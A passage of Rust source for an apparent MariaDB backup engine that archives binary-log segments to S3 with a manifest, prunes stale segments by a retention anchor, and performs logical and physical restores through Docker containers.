        let mut ship_failure: Option<(String, EngineError)> = None;
        for file in &to_ship {
            let key = Self::binlog_object_key(prefix, &self.name, file)?;
            match self
                .ship_one_binlog(s3_client, bucket, &container_name, file, &key)
                .await
            {
                Ok(()) => {
                    // Advance the manifest only past files that actually
                    // uploaded, so a mid-run failure never claims an unshipped
                    // segment is present.
                    manifest.last_shipped_file = Some(file.clone());
                    if !manifest.shipped_files.contains(file) {
                        manifest.shipped_files.push(file.clone());
                    }
                    shipped += 1;
                    info!(service = %self.name, binlog = %file, "Shipped MariaDB binlog segment");
                }
                Err(e) => {
                    // Stop at the first failure: segments must be shipped in
                    // order so the replay chain stays contiguous. Persist
                    // progress so far below.
                    warn!(
                        service = %self.name,
                        binlog = %file,
                        "Failed to ship MariaDB binlog segment, stopping run: {}",
                        e
                    );
                    ship_failure = Some((file.clone(), e));
                    break;
                }
            }
        }

        // 5. Persist the manifest reflecting what actually landed.
        if shipped > 0 {
            manifest.updated_at = chrono::Utc::now().to_rfc3339();
            if let Err(e) = self
                .write_binlog_manifest(s3_client, bucket, prefix, &manifest)
                .await
            {
                // The segments are uploaded; only the manifest write failed.
                // The next run re-reads the (stale) manifest and re-ships the
                // same segments idempotently (overwrite is a no-op of content).
                warn!(
                    service = %self.name,
                    "Shipped {} MariaDB binlog segment(s) but failed to update manifest: {}",
                    shipped,
                    e
                );
                return Err(e);
            }
        }

        if let Some((file, error)) = ship_failure {
            return Err(EngineError::failed(
                &self.name,
                format!(
                    "binary-log segment {file} did not upload to s3://{bucket}: {error}. \
                     {shipped} of {} segment(s) to ship were shipped before it (recorded in \
                     the manifest); the next run resumes from {file}",
                    to_ship.len()
                ),
            ));
        }

        Ok(shipped)
    }

    /// Whether the server writes binary logs (`@@global.log_bin`). It is
    /// a startup flag (`--log-bin`, from [`mariadb_server_command`]), so a
    /// container created without it has none until a container is created
    /// with it. Read-only.
    pub async fn binary_logging_enabled(&self, config: &MariaDbConfig) -> Result<bool> {
        let container_name = self.get_live_container_name(config);
        let output = self
            .run_container_command(
                &container_name,
                vec![
                    "sh".to_string(),
                    "-c".to_string(),
                    "if command -v mariadb >/dev/null 2>&1; then \
                         mariadb -N -B -uroot -e 'SELECT @@global.log_bin'; \
                     else \
                         mysql -N -B -uroot -e 'SELECT @@global.log_bin'; \
                     fi"
                    .to_string(),
                ],
                Some(vec![
                    format!("MYSQL_PWD={}", config.root_password),
                    format!("MARIADB_PWD={}", config.root_password),
                ]),
                Duration::from_secs(15),
            )
            .await?;
        parse_log_bin(&output).ok_or_else(|| {
            EngineError::failed(
                &self.name,
                format!(
                    "could not read whether binary logging is on in container \
                     '{container_name}': SELECT @@global.log_bin answered {:?}",
                    output.trim()
                ),
            )
        })
    }

    /// `FLUSH BINARY LOGS` — rotates the active binlog so it closes.
    async fn flush_binary_logs(&self, config: &MariaDbConfig) -> Result<()> {
        self.run_admin_sql(config, "FLUSH BINARY LOGS").await
    }

    /// Raw `SHOW BINARY LOGS` output (tab-separated rows: filename, size, ...).
    async fn show_binary_logs(&self, config: &MariaDbConfig) -> Result<String> {
        let container_name = self.get_live_container_name(config);
        self.run_container_command(
            &container_name,
            vec![
                "sh".to_string(),
                "-c".to_string(),
                "if command -v mariadb >/dev/null 2>&1; then \
                     mariadb -N -B -uroot -e 'SHOW BINARY LOGS'; \
                 else \
                     mysql -N -B -uroot -e 'SHOW BINARY LOGS'; \
                 fi"
                .to_string(),
            ],
            Some(vec![
                format!("MYSQL_PWD={}", config.root_password),
                format!("MARIADB_PWD={}", config.root_password),
            ]),
            Duration::from_secs(15),
        )
        .await
    }

    /// Stream a single binlog segment out of the container, gzipped, to its S3
    /// key.
    ///
    /// A segment is up to `max_binlog_size` (1 GiB by default), and larger when
    /// one transaction is, so it is never held in memory or on this host's
    /// disk: at most one upload part is buffered. The segment is closed, so its
    /// size is final and an incomplete read cannot pass for a whole one.
    async fn ship_one_binlog(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        container_name: &str,
        file: &str,
        key: &str,
    ) -> Result<()> {
        let path = format!("/var/lib/mysql/{}", file);
        let size = self.binlog_size(container_name, &path).await?;
        let (chunks_tx, chunks_rx) = tokio::sync::mpsc::channel(BINLOG_UPLOAD_CHANNEL_CAPACITY);
        upload_produced(
            s3_client,
            UploadTarget {
                bucket,
                key,
                service: &self.name,
                content_type: "application/x-gzip",
            },
            chunks_rx,
            gzip_file_out_of_container(&self.docker, container_name, &path, size, chunks_tx),
        )
        .await
        .map_err(|error| {
            EngineError::failed(
                &self.name,
                match error {
                    ProducedUploadError::Produce(CopyOutFailure::Cancelled) => format!(
                        "Reading binlog {file} from container {container_name} was cancelled"
                    ),
                    ProducedUploadError::Produce(CopyOutFailure::Failed(reason)) => format!(
                        "Failed to read binlog {file} from container {container_name}: {reason}"
                    ),
                    ProducedUploadError::Upload(error) => {
                        format!("Failed to upload binlog {file}: {error}")
                    }
                },
            )
        })?;
        Ok(())
    }

    /// Size of the closed segment at `path`. A restore refuses an empty
    /// segment, so shipping one would only hide that it was not readable.
    async fn binlog_size(&self, container_name: &str, path: &str) -> Result<u64> {
        let output = self
            .run_container_command(
                container_name,
                vec![
                    "sh".to_string(),
                    "-c".to_string(),
                    "wc -c < \"$1\"".to_string(),
                    "sh".to_string(),
                    path.to_string(),
                ],
                None,
                Duration::from_secs(15),
            )
            .await?;
        parse_binlog_size(&output).map_err(|reason| {
            EngineError::failed(
                &self.name,
                format!("Failed to size binlog {path} in container {container_name}: {reason}"),
            )
        })
    }

    /// Fetch + parse the binlog manifest from S3. Returns the default (empty)
    /// manifest when no manifest exists yet.
    async fn read_binlog_manifest(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        prefix: &str,
        // Service name the binlogs were ARCHIVED under. For in-place this is
        // `self.name`; for restore-to-new-service it must be the SOURCE service
        // name (the new service has a different name but no archived binlogs).
        name: &str,
    ) -> Result<BinlogManifest> {
        let key = Self::binlog_manifest_key(prefix, name);
        let resp = match s3_client.get_object().bucket(bucket).key(&key).send().await {
            Ok(r) => r,
            // Missing manifest is normal on first run.
            Err(_) => return Ok(BinlogManifest::default()),
        };

        let mut body = resp.body;
        let mut bytes = Vec::new();
        while let Some(chunk) = body.next().await {
            let chunk = chunk.map_err(|error| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to read binlog manifest body: {}", error),
                )
            })?;
            let new_len = (bytes.len() as u64)
                .checked_add(chunk.len() as u64)
                .ok_or_else(|| {
                    EngineError::failed(&self.name, "MariaDB binlog manifest size overflow")
                })?;
            if new_len > MAX_BINLOG_MANIFEST_BYTES {
                return Err(EngineError::failed(
                    &self.name,
                    format!(
                        "MariaDB binlog manifest exceeds the {} byte limit",
                        MAX_BINLOG_MANIFEST_BYTES
                    ),
                ));
            }
            bytes.extend_from_slice(&chunk);
        }

        let manifest = serde_json::from_slice::<BinlogManifest>(&bytes).map_err(|error| {
            EngineError::failed(
                &self.name,
                format!("Failed to parse binlog manifest: {}", error),
            )
        })?;
        Self::validate_binlog_manifest(&manifest).map_err(|error| {
            EngineError::failed(&self.name, format!("Binlog manifest s3://{}/{} is unsafe or invalid: {}. Refusing to use this manifest.",
                bucket,
                key,
                error))
        })?;
        Ok(manifest)
    }

    /// Serialize + PUT the manifest to S3.
    async fn write_binlog_manifest(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        prefix: &str,
        manifest: &BinlogManifest,
    ) -> Result<()> {
        let key = Self::binlog_manifest_key(prefix, &self.name);
        let body = serde_json::to_vec(manifest).map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to serialize binlog manifest: {}", e),
            )
        })?;
        s3_client
            .put_object()
            .bucket(bucket)
            .key(&key)
            .body(aws_sdk_s3::primitives::ByteStream::from(body))
            .content_type("application/json")
            .send()
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!(
                        "Failed to upload binlog manifest to s3://{}/{}: {}",
                        bucket, key, e
                    ),
                )
            })?;
        Ok(())
    }

    /// Parse `SHOW BINARY LOGS` output into segment filenames, in order.
    /// Each row is tab-separated (`filename\tsize[\t...]`); blank lines and
    /// the `Log_name` header (when present) are ignored.
    pub(crate) fn parse_show_binary_logs(raw: &str) -> Result<Vec<String>> {
        raw.lines()
            .filter_map(|line| {
                let name = line.split('\t').next()?.trim();
                if name.is_empty() || name == "Log_name" {
                    return None;
                }
                Some(Self::normalize_binlog_filename(name))
            })
            .collect()
    }

    /// All segments except the last — the last one is the currently-active
    /// file that is still being written and must not be shipped.
    pub(crate) fn closed_binlog_files(all_files: &[String]) -> Vec<String> {
        if all_files.len() <= 1 {
            return Vec::new();
        }
        all_files[..all_files.len() - 1].to_vec()
    }

    /// Given the full ordered segment list and the manifest's
    /// `last_shipped_file`, compute the segments to ship this run:
    /// closed (not the active/last file), strictly lexicographically greater
    /// than `last_shipped_file`. `mysql-bin.NNNNNN` names sort correctly
    /// lexicographically.
    pub(crate) fn binlogs_to_ship(all_files: &[String], last_shipped: Option<&str>) -> Vec<String> {
        Self::closed_binlog_files(all_files)
            .into_iter()
            .filter(|f| match last_shipped {
                Some(last) => f.as_str() > last,
                None => true,
            })
            .collect()
    }

    /// S3 object key for a single gzipped binlog segment.
    /// `{prefix}/external_services/mariadb/{service}/binlog/{file}.gz`
    /// (the leading `{prefix}/` is dropped when `prefix` is empty).
    pub(crate) fn binlog_object_key(
        prefix: &str,
        service_name: &str,
        file: &str,
    ) -> Result<String> {
        Self::validate_binlog_filename(file)?;
        let tail = format!(
            "external_services/mariadb/{}/binlog/{}.gz",
            service_name, file
        );
        Ok(if prefix.is_empty() {
            tail
        } else {
            format!("{}/{}", prefix, tail)
        })
    }

    /// S3 object key for the binlog manifest.
    /// `{prefix}/external_services/mariadb/{service}/binlog/manifest.json`.
    pub(crate) fn binlog_manifest_key(prefix: &str, service_name: &str) -> String {
        let tail = format!(
            "external_services/mariadb/{}/binlog/manifest.json",
            service_name
        );
        if prefix.is_empty() {
            tail
        } else {
            format!("{}/{}", prefix, tail)
        }
    }

    // ── Binary-log retention (PITR "prune what nothing can need" half) ─────
    //
    // `archive_binlogs` only ever ADDS objects. Without a counterpart the
    // `binlog/` prefix grows without bound for the life of the service, which
    // on a busy database is the single largest unbounded S3 cost Temps can
    // create. The Postgres side gets this for free (`wal-g delete garbage
    // ARCHIVES` during a backup delete); MariaDB's archiver is ours, so the
    // pruning is ours too.
    //
    // The retention rule is the same one WAL-G applies: a segment is
    // unreachable once NO retained base backup could ever replay it. PITR
    // replay always starts at the base's own recorded `binlog_file`, so the
    // anchor is the coordinate of the OLDEST base backup still retained.
    // Everything strictly older than that anchor is dead weight.
    //
    // This deletes real backup data, so every uncertainty resolves to "keep":
    // no anchor => no deletion, unorderable filename => no deletion, failed
    // delete => stop and leave the manifest claiming the segment is present.

    /// Split a binlog filename into (basename, numeric suffix) — e.g.
    /// `mysql-bin.000123` -> `("mysql-bin", "000123")`. `None` when the name
    /// is not MariaDB's `NAME.NNNNNN` shape.
    pub(crate) fn split_binlog_name(file: &str) -> Option<(&str, &str)> {
        let (base, suffix) = file.rsplit_once('.')?;
        if base.is_empty() || suffix.is_empty() || !suffix.chars().all(|c| c.is_ascii_digit()) {
            return None;
        }
        Some((base, suffix))
    }

    /// Whether `candidate` is *provably* an older segment than `anchor`.
    ///
    /// The rest of the binlog code (`binlogs_to_ship`, `fetch_binlogs_for_replay`)
    /// orders segments lexicographically, which is only equivalent to numeric
    /// ordering while the zero-padded suffix keeps a fixed width. Shipping /
    /// replaying under a violated assumption merely re-ships or over-replays;
    /// DELETING under one destroys recovery data. So this predicate demands
    /// the strong form — same basename, same suffix width — and answers
    /// `false` (keep) for anything it cannot order with certainty.
    pub(crate) fn binlog_is_strictly_older(candidate: &str, anchor: &str) -> bool {
        match (
            Self::split_binlog_name(candidate),
            Self::split_binlog_name(anchor),
        ) {
            (Some((candidate_base, candidate_seq)), Some((anchor_base, anchor_seq))) => {
                candidate_base == anchor_base
                    && candidate_seq.len() == anchor_seq.len()
                    && candidate_seq < anchor_seq
            }
            _ => false,
        }
    }

    /// Read the PITR anchor (`binlog_file`) out of a physical base backup's
    /// `metadata.json` companion.
    ///
    /// `Ok(None)` when the location is not a physical base, or the base was
    /// taken with binary logging off (`pitr: false` / empty `binlog_file`) —
    /// such a base records no replay start, so it cannot justify retaining any
    /// binlog segment. Errors (missing/unparseable companion) propagate so the
    /// caller can decline to prune rather than guess.
    pub async fn base_binlog_anchor(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        base_location: &str,
    ) -> Result<Option<String>> {
        let base_key = Self::backup_key_from_location(base_location, bucket);
        if !Self::is_physical_base_location(&base_key) {
            return Ok(None);
        }
        let metadata = self
            .fetch_base_metadata(s3_client, bucket, &base_key)
            .await?;
        let pitr = metadata
            .get("pitr")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        let file = metadata
            .get("binlog_file")
            .and_then(|v| v.as_str())
            .unwrap_or("");
        if !pitr || file.is_empty() {
            return Ok(None);
        }
        if !is_safe_binlog_file_name(file) {
            return Err(EngineError::failed(
                &self.name,
                format!(
                    "Base metadata for s3://{}/{} records an unsafe binlog_file '{}'; \
                 refusing to use it as a retention anchor",
                    bucket, base_key, file
                ),
            ));
        }
        Ok(Some(file.to_string()))
    }

    /// Delete archived binlog segments strictly older than
    /// `oldest_retained_binlog_file` and rewrite the manifest to match.
    /// Returns the number of S3 objects deleted.
    ///
    /// The caller supplies the anchor: the `binlog_file` coordinate of the
    /// OLDEST base backup still retained for this service (see
    /// [`Self::base_binlog_anchor`]). Passing the anchor of anything other
    /// than the oldest retained base would delete segments a retained base
    /// still needs, so callers must not shortcut it.
    ///
    /// Only segments listed in the manifest are considered — an object in the
    /// `binlog/` prefix that the manifest does not claim is left alone rather
    /// than swept, because the manifest is the only record of what this
    /// service actually shipped.
    ///
    /// `last_shipped_file` is never modified: it is the high-water mark that
    /// gates future shipping, and rewinding it would re-ship every segment.
    ///
    /// Shares the archiver's read-modify-write manifest race (health checks run
    /// concurrently across services, sequentially per service). It is benign
    /// here for the same reason: a concurrent archive can only ADD segments
    /// newer than the anchor, never resurrect one older than it, so the worst
    /// case is a clobbered manifest that the next archive run re-writes.
    pub async fn prune_stale_binlogs(
        &self,
        s3_client: &aws_sdk_s3::Client,
        s3_source: &temps_entities::s3_sources::Model,
        oldest_retained_binlog_file: &str,
    ) -> Result<usize> {
        if !is_safe_binlog_file_name(oldest_retained_binlog_file) {
            return Err(EngineError::failed(
                &self.name,
                format!(
                    "Refusing to prune binlogs against unsafe anchor '{}'",
                    oldest_retained_binlog_file
                ),
            ));
        }

        let bucket = &s3_source.bucket_name;
        let prefix = s3_source.bucket_path.trim_matches('/');

        let mut manifest = self
            .read_binlog_manifest(s3_client, bucket, prefix, &self.name)
            .await?;
        if manifest.shipped_files.is_empty() {
            return Ok(0);
        }

        let stale: Vec<String> = manifest
            .shipped_files
            .iter()
            .filter(|file| Self::binlog_is_strictly_older(file, oldest_retained_binlog_file))
            .cloned()
            .collect();
        if stale.is_empty() {
            return Ok(0);
        }

        let mut deleted: Vec<String> = Vec::with_capacity(stale.len());
        for file in &stale {
            let key = Self::binlog_object_key(prefix, &self.name, file)?;
            match s3_client
                .delete_object()
                .bucket(bucket)
                .key(&key)
                .send()
                .await
            {
                Ok(_) => {
                    deleted.push(file.clone());
                }
                Err(e) => {
                    // Stop at the first failure and keep the manifest honest:
                    // an entry we could not delete stays listed as present.
                    warn!(
                        service = %self.name,
                        binlog = %file,
                        "Failed to delete stale MariaDB binlog s3://{}/{}, stopping prune run: {}",
                        bucket, key, e
                    );
                    break;
                }
            }
        }

        if deleted.is_empty() {
            return Ok(0);
        }

        manifest
            .shipped_files
            .retain(|file| !deleted.contains(file));
        manifest.updated_at = chrono::Utc::now().to_rfc3339();
        if let Err(e) = self
            .write_binlog_manifest(s3_client, bucket, prefix, &manifest)
            .await
        {
            // The objects are gone; only the bookkeeping write failed. Surface
            // it — a manifest that still lists deleted segments makes the next
            // PITR fail loudly on a 404 download instead of silently skipping
            // them, which is the outcome we want, but the operator should know.
            return Err(EngineError::failed(
                &self.name,
                format!(
                    "Deleted {} stale MariaDB binlog segment(s) but failed to update the manifest \
                 (it still lists them; the next PITR will fail on a missing segment until the \
                 next successful archive run rewrites it): {}",
                    deleted.len(),
                    e
                ),
            ));
        }

        // Debug, not info: the caller logs the operator-facing summary with
        // the service id attached. Two info lines per prune is just noise.
        debug!(
            service = %self.name,
            deleted = deleted.len(),
            anchor = %oldest_retained_binlog_file,
            "Deleted MariaDB binlog segments older than the oldest retained physical base"
        );

        Ok(deleted.len())
    }

    async fn dump_all_databases_to_gzip_file(
        &self,
        config: &MariaDbConfig,
        output_path: &std::path::Path,
    ) -> Result<()> {
        use std::io::Write;

        let container_name = self.get_live_container_name(config);
        let env = [
            format!("MYSQL_PWD={}", config.root_password),
            format!("MARIADB_PWD={}", config.root_password),
        ];
        let cmd = [
            "sh".to_string(),
            "-c".to_string(),
            DUMP_DATABASES_SHELL.to_string(),
        ];

        tokio::time::timeout(MARIADB_BACKUP_EXEC_TIMEOUT, async {
            let exec = self
                .docker
                .create_exec(
                    &container_name,
                    CreateExecOptions {
                        cmd: Some(cmd.iter().map(|s| s.as_str()).collect()),
                        env: Some(env.iter().map(|s| s.as_str()).collect()),
                        attach_stdout: Some(true),
                        attach_stderr: Some(true),
                        ..Default::default()
                    },
                )
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!("Failed to create MariaDB dump exec: {}", e),
                    )
                })?;

            let mut encoder = flate2::write::GzEncoder::new(
                std::fs::File::create(output_path)?,
                flate2::Compression::default(),
            );
            let mut stderr = String::new();

            let output = self.docker.start_exec(&exec.id, None).await.map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to start MariaDB dump exec: {}", e),
                )
            })?;

            if let bollard::exec::StartExecResults::Attached { mut output, .. } = output {
                while let Some(result) = output.next().await {
                    match result {
                        Ok(bollard::container::LogOutput::StdOut { message }) => {
                            encoder.write_all(&message)?;
                        }
                        Ok(bollard::container::LogOutput::StdErr { message }) => {
                            stderr.push_str(&String::from_utf8_lossy(&message));
                        }
                        Ok(_) => {}
                        Err(e) => {
                            return Err(EngineError::failed(
                                &self.name,
                                format!("Failed to stream MariaDB dump output: {}", e),
                            ));
                        }
                    }
                }
            }

            encoder.finish()?;

            let inspect = self.docker.inspect_exec(&exec.id).await.map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to inspect MariaDB dump exec: {}", e),
                )
            })?;
            let exit_code = inspect.exit_code.unwrap_or(-1);
            if exit_code != 0 {
                return Err(EngineError::failed(
                    &self.name,
                    format!(
                        "MariaDB dump failed with exit code {}: {}",
                        exit_code,
                        stderr.trim()
                    ),
                ));
            }

            let size_bytes = std::fs::metadata(output_path)?.len();
            if size_bytes == 0 {
                return Err(EngineError::failed(
                    &self.name,
                    "MariaDB backup failed: dump file has zero size",
                ));
            }

            if !stderr.trim().is_empty() {
                debug!("MariaDB dump stderr: {}", stderr.trim());
            }

            Ok(())
        })
        .await
        .map_err(|_| {
            EngineError::failed(
                &self.name,
                format!(
                    "MariaDB dump timed out after {}s",
                    MARIADB_BACKUP_EXEC_TIMEOUT.as_secs()
                ),
            )
        })?
    }

    async fn restore_sql_file(
        &self,
        config: &MariaDbConfig,
        sql_path: &std::path::Path,
    ) -> Result<()> {
        let container_name = self.get_live_container_name(config);
        let restore_filename = "temps_mariadb_restore.sql";

        // Streamed, so memory does not grow with the dump's size.
        super::container_upload::upload_file_to_container(
            &self.docker,
            &container_name,
            sql_path,
            "/tmp",
            restore_filename,
            0o644,
        )
        .await
        .map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to upload MariaDB restore SQL: {}", e),
            )
        })?;

        let restore_path = format!("/tmp/{}", restore_filename);
        let restore_cmd = format!(
            "if command -v mariadb >/dev/null 2>&1; then \
                 mariadb -uroot < {}; \
             else \
                 mysql -uroot < {}; \
             fi",
            restore_path, restore_path
        );
        let env = vec![
            format!("MYSQL_PWD={}", config.root_password),
            format!("MARIADB_PWD={}", config.root_password),
        ];

        let result = super::exec_util::run_exec(
            &self.docker,
            &container_name,
            vec!["sh".into(), "-c".into(), restore_cmd],
            Some(env),
            MARIADB_BACKUP_EXEC_TIMEOUT,
        )
        .await;

        let _ = super::exec_util::run_exec(
            &self.docker,
            &container_name,
            vec!["rm".into(), "-f".into(), restore_path],
            None,
            Duration::from_secs(30),
        )
        .await;

        result.map(|_| ())
    }

    // ── Physical (PITR) restore helpers ────────────────────────────────────
    //
    // A physical base backup is a gzipped `mariadb-backup --stream=mbstream`
    // stream (`base.mbstream.gz`). Restoring it is the documented
    // prepare/copy-back dance:
    //   1. gunzip the stream onto the host,
    //   2. mbstream-extract it into a staging dir inside a helper container
    //      that shares the service's data volume,
    //   3. `mariadb-backup --prepare` the staging dir (apply redo logs),
    //   4. wipe the (empty) datadir and `--copy-back` into it,
    //   5. chown back to mysql so the server can read it on start.
    //
    // Getting the stream INTO the helper: the helper is *created* (not started)
    // with `volumes_from = [service_container]`, then we `upload_to_container`
    // the gunzipped mbstream to `/var/tmp/restore.mbstream` on its writable
    // layer (the Docker archive-upload API works on a created/stopped
    // container). Only then do we start it to run the swap script. This avoids
    // bind mounts (which `volumes_from` cannot express) and avoids feeding the
    // stream over an exec stdin pipe (which the log-mux would corrupt).

    /// True when this backup location is a LEGACY single-object physical
    /// (`mariadb-backup` mbstream) base.
    ///
    /// This is the pre-WAL-G layout only. Callers asking the broader question
    /// "can PITR replay onto this base?" must use
    /// [`Self::is_physical_base_backup_location`] instead — today's
    /// `MariadbPhysicalEngine` writes a WAL-G repository, never a
    /// `base.mbstream.gz` object, so this predicate alone is false for every
    /// backup the current engine produces.
    ///
    /// `pub` because the generic restore orchestrator (`temps-backup`) has to
    /// classify a MariaDB backup location the *same* way this engine does when
    /// it builds the restore plan preview. Two independent copies of the
    /// predicate would let the preview promise a physical restore the executor
    /// then performs logically (or vice versa).
    pub fn is_physical_base_location(location: &str) -> bool {
        location.ends_with("base.mbstream.gz")
    }

    /// True when the backup location points at a WAL-G repository rather than
    /// a single legacy mbstream object.
    ///
    /// `pub` for the same reason as [`Self::is_physical_base_location`]: the
    /// orchestrator classifies locations this engine produced.
    pub fn is_walg_repository_location(location: &str) -> bool {
        location.trim_end_matches('/').ends_with("/walg")
    }

    /// True when `location` is a physical (`mariadb-backup`) base in EITHER
    /// on-disk layout — the WAL-G repository written by today's
    /// `MariadbPhysicalEngine`, or the legacy single `base.mbstream.gz`
    /// object still present in older buckets.
    ///
    /// This is the predicate that answers "can this back a PITR forward-roll,
    /// and does restoring it replace the whole datadir (including the `mysql`
    /// system schema)?" — the two questions the orchestrator actually asks.
    /// It deliberately mirrors the dispatch inside [`Self::restore_pitr`] and
    /// [`super::ExternalServiceProvider::restore_in_place`] so the guard, the
    /// plan preview, and the executor cannot disagree: classifying only the
    /// legacy layout made the orchestrator reject every backup the current
    /// engine writes, so MariaDB PITR was unreachable through the API even
    /// though the engine implemented it.
    pub fn is_physical_base_backup_location(location: &str) -> bool {
        Self::is_walg_repository_location(location) || Self::is_physical_base_location(location)
    }

    /// Derive the `metadata.json` companion key from a base backup key by
    /// replacing the last path segment. Mirrors
    /// `temps_backup::engines::v2_common::derive_metadata_key`.
    pub(crate) fn derive_metadata_key(base_key: &str) -> String {
        match base_key.rsplit_once('/') {
            Some((dir, _last)) => format!("{}/metadata.json", dir),
            None => format!("{}.metadata.json", base_key),
        }
    }

    /// Download the `metadata.json` companion for a base backup and parse it.
    async fn fetch_base_metadata(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        base_key: &str,
    ) -> Result<serde_json::Value> {
        let metadata_key = Self::derive_metadata_key(base_key);
        let resp = s3_client
            .get_object()
            .bucket(bucket)
            .key(&metadata_key)
            .send()
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!(
                        "Failed to download base metadata from s3://{}/{}: {}",
                        bucket, metadata_key, e
                    ),
                )
            })?;
        let bytes = resp
            .body
            .collect()
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to read base metadata body: {}", e),
                )
            })?
            .into_bytes();
        serde_json::from_slice::<serde_json::Value>(&bytes).map_err(|e| {
            EngineError::failed(
                &self.name,
                format!("Failed to parse base metadata.json: {}", e),
            )
        })
    }

    /// Download `base.mbstream.gz` from S3, gunzip it, and write the raw
    /// mbstream to `dest` on the host.
    async fn download_and_gunzip_base(
        &self,
        s3_client: &aws_sdk_s3::Client,
        bucket: &str,
        base_key: &str,
        dest: &std::path::Path,
    ) -> Result<()> {
        let resp = s3_client
            .get_object()
            .bucket(bucket)
            .key(base_key)
            .send()
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!(
                        "Failed to download physical base from s3://{}/{}: {}",
                        bucket, base_key, e
                    ),
                )
            })?;

        Self::stream_gzip_body_to_file_bounded(
            resp.body,
            dest,
            "physical base backup",
            MAX_RESTORE_COMPRESSED_BYTES,
            MAX_RESTORE_UNCOMPRESSED_BYTES,
        )
        .await?;
        Ok(())
    }

    /// Perform a physical (mbstream) restore into the named container's data
    /// volume. The container is expected to be the service's live container
    /// (running or not); on return the container is restarted and healthy.
    ///
    /// Sequence mirrors postgres' ephemeral-helper data swap:
    /// disable restart policy → stop → run helper (extract/prepare/copy-back/
    /// chown) → re-enable restart policy → start → wait healthy.
    async fn physical_restore_into_container(
        &self,
        config: &MariaDbConfig,
        mbstream_host_path: &std::path::Path,
    ) -> Result<()> {
        let container_name = self.get_live_container_name(config);

        // 1. Disable restart policy FIRST so Docker doesn't bounce the
        //    container back up while the helper holds the volume.
        info!(
            "Disabling restart policy and stopping container {} for MariaDB physical restore",
            container_name
        );
        self.docker
            .update_container(
                &container_name,
                bollard::models::ContainerUpdateBody {
                    restart_policy: Some(bollard::models::RestartPolicy {
                        name: Some(bollard::models::RestartPolicyNameEnum::NO),
                        maximum_retry_count: None,
                    }),
                    ..Default::default()
                },
            )
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to disable restart policy: {}", e),
                )
            })?;

        // 2. Stop the container so the helper has exclusive access to the
        //    datadir volume.
        let _ = self
            .docker
            .stop_container(
                &container_name,
                Some(bollard::query_parameters::StopContainerOptions {
                    t: Some(30),
                    signal: None,
                }),
            )
            .await;

        // 3. Run the helper that extracts, prepares, and copy-backs the base.
        let swap_result = self
            .run_physical_restore_helper(config, &container_name, mbstream_host_path)
            .await;

        // 4. Always re-enable the restart policy, even if the swap failed, so a
        //    later manual start brings the service back under supervision.
        if let Err(e) = self
            .docker
            .update_container(
                &container_name,
                bollard::models::ContainerUpdateBody {
                    restart_policy: Some(bollard::models::RestartPolicy {
                        name: Some(bollard::models::RestartPolicyNameEnum::ALWAYS),
                        maximum_retry_count: None,
                    }),
                    ..Default::default()
                },
            )
            .await
        {
            warn!("Failed to re-enable restart policy after restore: {}", e);
        }

        swap_result?;

        // 5. Start the container on the restored datadir and wait for health.
        self.docker
            .start_container(
                &container_name,
                None::<bollard::query_parameters::StartContainerOptions>,
            )
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to start MariaDB container after restore: {}", e),
                )
            })?;
        self.wait_for_container_health(&self.docker, &container_name)
            .await?;

        info!("MariaDB physical restore completed for {}", container_name);
        Ok(())
    }

    fn parse_optional_walg_restore_coordinate(
        logs: &str,
    ) -> Result<Option<MariaDbBinlogCoordinate>> {
        if let Some(line) = logs.lines().find_map(|line| {
            line.split_once("TEMPS_BINLOG_COORD=")
                .map(|(_, value)| value)
        }) {
            let mut fields = line.split_whitespace();
            let file = fields
                .next()
                .filter(|value| !value.is_empty())
                .ok_or_else(|| {
                    EngineError::engine_failure(
                        "MariaDB",
                        "xtrabackup_binlog_info has no binlog filename",
                    )
                })?;
            let position = fields
                .next()
                .filter(|value| !value.is_empty())
                .ok_or_else(|| {
                    EngineError::engine_failure("MariaDB", "xtrabackup_binlog_info has no position")
                })?;
            return Ok(Some(MariaDbBinlogCoordinate {
                file: Self::normalize_binlog_filename(file)?,
                position: Self::parse_binlog_position(position, "xtrabackup_binlog_info")?,
                gtid: fields.next().unwrap_or_default().to_string(),
            }));
        }

        for line in logs.lines() {
            let Some((_, coordinate)) = line.split_once("Last binlog file ") else {
                continue;
            };
            let Some((file, position)) = coordinate.split_once(", position ") else {
                continue;
            };
            let position = position.split_whitespace().next().unwrap_or_default();
            if !file.is_empty() && !position.is_empty() {
                return Ok(Some(MariaDbBinlogCoordinate {
                    file: Self::normalize_binlog_filename(file)?,
                    position: Self::parse_binlog_position(position, "WAL-G prepare log")?,
                    gtid: String::new(),
                }));
            }
        }

        Ok(None)
    }

    #[cfg(test)]
    fn parse_walg_restore_coordinate(logs: &str) -> Result<MariaDbBinlogCoordinate> {
        Self::parse_optional_walg_restore_coordinate(logs)?.ok_or_else(|| {
            EngineError::engine_failure(
                "MariaDB",
                "WAL-G restore did not emit a MariaDB binlog coordinate",
            )
        })
    }

    /// Create (don't start) the helper, upload the mbstream onto its writable
    /// layer, then start it to run extract → prepare → copy-back → chown.
    async fn run_physical_restore_helper(
        &self,
        config: &MariaDbConfig,
        container_name: &str,
        mbstream_host_path: &std::path::Path,
    ) -> Result<()> {
        use bollard::models::{ContainerCreateBody, HostConfig};

        let helper_name = format!("{}-restore-helper", container_name);
        // Best-effort cleanup of a leftover helper from a prior failed run.
        let _ = self
            .docker
            .remove_container(
                &helper_name,
                Some(bollard::query_parameters::RemoveContainerOptions {
                    force: true,
                    v: false,
                    ..Default::default()
                }),
            )
